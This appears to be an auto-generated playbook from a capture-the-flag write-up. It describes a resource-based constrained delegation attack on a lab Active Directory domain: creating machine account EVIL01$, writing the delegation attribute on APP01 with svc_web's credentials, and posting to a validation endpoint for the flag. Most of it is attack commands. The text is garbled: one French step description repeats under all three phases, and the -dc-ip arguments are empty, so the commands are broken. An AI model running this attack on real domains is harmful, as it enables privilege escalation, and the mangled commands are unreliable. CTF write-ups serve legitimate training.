# Core Systems : Q12 · RBCD via LDAP simple bind

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0D8B964553D6CDCC`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: ad/core-systems-q12.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/ad/core-systems-q12.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

Le compte svc_web peut créer des objets machine via le MAQ et écrire msDS-AllowedToActOnBehalfOfOtherIdentity sur APP01 via un LDAP simple bind. On crée une machine EVIL01$, on lui délègue l'accès à APP01, et on frappe l'endpoint de validation RBCD.

## Concept

Le compte svc_web peut créer des objets machine via le MAQ et écrire msDS-AllowedToActOnBehalfOfOtherIdentity sur APP01 via un LDAP simple bind. On crée une machine EVIL01$, on lui délègue l'accès à APP01, et on frappe l'endpoint de validation RBCD.

## Objective

Reproduce the documented solution for Core Systems : Q12 · RBCD via LDAP simple bind and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

curl

## Phases

### exploitation: Exploitation

Étape 1 : Créer la machine EVIL01$ Étape 2 : Écrire l'attribut RBCD Un simple bind LDAP avec svc_web suffit pour modifier msDS-AllowedToActOnBehalfOfOtherIdentity sur CN=APP01,OU=Servers,DC=valdoria,DC=fbi,DC=lab : Étape 3 : Valider La réponse retourne {"status":"verified","flag":"<REDACTED_FLAG>"}.

```bash
addcomputer.py -computer-name 'EVIL01$' -computer-pass 'EvilPass123!' \
  -dc-ip  'VALDORIA.FBI.LAB/svc_web:W3bSvc!2024@FBI'
```

### exploitation: Exploitation (command 2)

Étape 1 : Créer la machine EVIL01$ Étape 2 : Écrire l'attribut RBCD Un simple bind LDAP avec svc_web suffit pour modifier msDS-AllowedToActOnBehalfOfOtherIdentity sur CN=APP01,OU=Servers,DC=valdoria,DC=fbi,DC=lab : Étape 3 : Valider La réponse retourne {"status":"verified","flag":"<REDACTED_FLAG>"}.

```bash
rbcd.py -f 'EVIL01$' -t 'APP01$' -dc-ip  \
  'VALDORIA.FBI.LAB/svc_web:W3bSvc!2024@FBI' -action write
```

### exploitation: Exploitation (command 3)

Étape 1 : Créer la machine EVIL01$ Étape 2 : Écrire l'attribut RBCD Un simple bind LDAP avec svc_web suffit pour modifier msDS-AllowedToActOnBehalfOfOtherIdentity sur CN=APP01,OU=Servers,DC=valdoria,DC=fbi,DC=lab : Étape 3 : Valider La réponse retourne {"status":"verified","flag":"<REDACTED_FLAG>"}.

```bash
curl -k -X POST https://{target_ip}:8446/verify/rbcd \
  -H 'Content-Type: application/json' \
  -d '{"machine":"EVIL01$","target":"APP01$"}'
```

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `ad/core-systems-q12.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/ad/core-systems-q12.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
